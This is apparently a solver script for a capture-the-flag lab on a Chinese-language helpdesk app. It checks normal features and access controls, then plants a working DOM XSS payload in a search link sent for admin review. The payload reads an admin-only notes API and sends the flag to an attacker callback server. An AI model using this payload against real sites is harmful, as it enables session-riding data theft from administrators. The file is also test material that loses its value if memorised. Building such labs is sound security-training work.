#!/usr/bin/env python3
"""Independent player-path proof for the DOM XSS helpdesk lab.

Runs in a separate, non-privileged attacker container and only uses the
player-visible HTTP surface:
  1. normal business checks (articles, search, categories, pages)
  2. permission boundary checks (anonymous/customer cannot read admin notes,
     the Flag is absent from every public page/asset/API response)
  3. register a customer, create a ticket, reply to it
  4. submit a crafted same-site search link for administrator review; the
     target-local admin Chromium opens it, the location.hash -> innerHTML
     DOM XSS executes in the admin origin, reads the admin-only internal
     notes API and calls back with the exact Flag
The expected Flag is compared in memory only and never printed.
"""
import http.cookiejar
import http.server
import json
import os
import re
import threading
import urllib.error
import urllib.parse
import urllib.request
import uuid

BASE = os.environ.get("TARGET_URL", "http://dom-xss-target:8080").rstrip("/")
CALLBACK_HOST = os.environ.get("CALLBACK_HOST", "attacker")
CALLBACK_PORT = int(os.environ.get("CALLBACK_PORT", "9090"))
EXPECTED = os.environ["EXPECTED_FLAG"]
if not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", EXPECTED):
    raise SystemExit("Expected Flag format is invalid")

arrived = threading.Event()
received = {"flag": None}


class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        candidate = urllib.parse.parse_qs(parsed.query).get("flag", [None])[0]
        if parsed.path == "/cb" and candidate == EXPECTED:
            received["flag"] = candidate
            arrived.set()
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

    def log_message(self, *_):
        pass


server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Callback)
threading.Thread(target=server.serve_forever, daemon=True).start()


class Client:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))
        self.csrf = None

    def request(self, path, data=None, expect=None):
        headers = {"Content-Type": "application/json"}
        if self.csrf and data is not None:
            headers["X-CSRF-Token"] = self.csrf
        body = json.dumps(data).encode() if data is not None else None
        req = urllib.request.Request(BASE + path, data=body, headers=headers)
        try:
            with self.opener.open(req, timeout=20) as resp:
                status, text = resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            status, text = err.code, err.read().decode("utf-8", "replace")
        if expect is not None:
            assert status == expect, f"{path}: expected {expect}, got {status}"
        return status, text

    def json(self, path, data=None, expect=200):
        _, text = self.request(path, data, expect)
        return json.loads(text)


anon = Client()
print("[1/6] Normal business: pages, categories, articles, search")
for path in ("/", "/articles", "/search", "/login", "/register", "/tickets",
             "/review", "/share-card", "/admin", "/embed/card.html",
             "/assets/app.js", "/assets/style.css"):
    _, page = anon.request(path, expect=200)
    assert EXPECTED not in page, f"Flag leaked in public resource {path}"
home = anon.request("/", expect=200)[1]
assert "栖云帮助中心" in home and 'href="#"' not in home
cats = anon.json("/api/categories")["categories"]
assert len(cats) == 4, cats
articles = anon.json("/api/articles")["articles"]
assert len(articles) == 12, len(articles)
hits = anon.json("/api/articles?q=" + urllib.parse.quote("发票"))["articles"]
assert any(a["slug"] == "invoice-guide" for a in hits), hits
article = anon.json("/api/article?slug=invoice-guide")["article"]
assert "发票" in article["body"]
assert EXPECTED not in json.dumps(articles) and EXPECTED not in json.dumps(article)
anon.request("/api/article?slug=new-editor-preview", expect=404)  # draft/internal hidden

print("[2/6] Permission boundaries before login")
anon.request("/api/admin/internal-notes", expect=401)
anon.request("/api/admin/overview", expect=401)
anon.request("/api/tickets", expect=401)
health = anon.json("/healthz")
assert health["counts"]["users"] >= 7 and health["counts"]["internal_notes"] == 3, health

print("[3/6] Register a customer and use tickets normally")
player = Client()
username = "player_" + uuid.uuid4().hex[:10]
reg = player.json("/api/register", {
    "username": username, "display_name": "测试玩家",
    "password": "PlayerPass2026!"}, expect=200)
player.csrf = reg["csrf"]
assert reg["user"]["role"] == "customer"
player.request("/api/admin/internal-notes", expect=403)
player.request("/api/admin/overview", expect=403)
ticket = player.json("/api/tickets", {
    "subject": "搜索结果排序问题", "category": "product", "priority": "normal",
    "body": "搜索发票时第一条结果不是发票说明，请帮忙确认。"}, expect=201)
ticket_id = ticket["ticket_id"]
detail = player.json(f"/api/tickets/{ticket_id}")
assert detail["ticket"]["subject"] == "搜索结果排序问题"
assert len(detail["messages"]) == 1
assert all(not m["internal_note"] for m in detail["messages"])
player.json(f"/api/tickets/{ticket_id}/messages",
            {"body": "补充一下：用手机浏览器也会这样。"})
detail = player.json(f"/api/tickets/{ticket_id}")
assert len(detail["messages"]) == 2
# Another customer cannot read this ticket.
other = Client()
other_reg = other.json("/api/register", {
    "username": "other_" + uuid.uuid4().hex[:10], "display_name": "其他用户",
    "password": "OtherPass2026!"}, expect=200)
other.csrf = other_reg["csrf"]
other.request(f"/api/tickets/{ticket_id}", expect=404)

print("[4/6] Submit a crafted search link for administrator review")
callback = f"http://{CALLBACK_HOST}:{CALLBACK_PORT}/cb?flag="
payload_js = (
    "fetch('/api/admin/internal-notes').then(r=>r.json())"
    ".then(d=>{var m=JSON.stringify(d).match(/TTP\\{[a-z2-7]{16}\\}/);"
    "if(m)fetch('" + callback + "'+encodeURIComponent(m[0]));})"
)
payload = "<img src=x onerror=\"" + payload_js + "\">"
review_url = "/search#q=" + urllib.parse.quote(payload, safe="")
review = player.json("/api/review-requests", {
    "url": review_url,
    "reason": "这个搜索链接打开后页面显示不正常，请管理员帮忙核对。"}, expect=201)
assert review["status"] == "pending"

print("[5/6] Wait for the admin Chromium DOM XSS callback with the exact Flag")
assert arrived.wait(90), "Admin browser did not return the expected Flag"
assert received["flag"] == EXPECTED

print("[6/6] Review request is marked completed by the administrator")
for _ in range(30):
    mine = player.json("/api/review-requests")["review_requests"]
    mine = [r for r in mine if r["id"] == review["review_id"]]
    if mine and mine[0]["status"] == "completed":
        break
    threading.Event().wait(2)
assert mine and mine[0]["status"] == "completed", mine
server.shutdown()
print("PASS: hash DOM XSS -> admin Chromium review -> internal notes API -> exact Flag")
